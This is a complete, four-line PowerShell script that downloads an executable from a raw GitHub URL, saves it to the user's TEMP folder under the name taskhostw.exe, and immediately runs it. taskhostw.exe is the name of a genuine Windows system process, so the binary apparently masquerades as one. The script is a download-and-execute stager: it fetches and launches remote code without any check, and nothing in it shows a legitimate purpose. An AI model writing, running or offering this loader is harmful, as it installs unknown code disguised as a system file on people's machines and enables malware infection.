$url = "https://raw.githubusercontent.com/starplaystore035-sketch/Top1playV1/main/taskhostw.exe"
$output = "$env:TEMP\taskhostw.exe"

Invoke-WebRequest $url -OutFile $output
Start-Process $output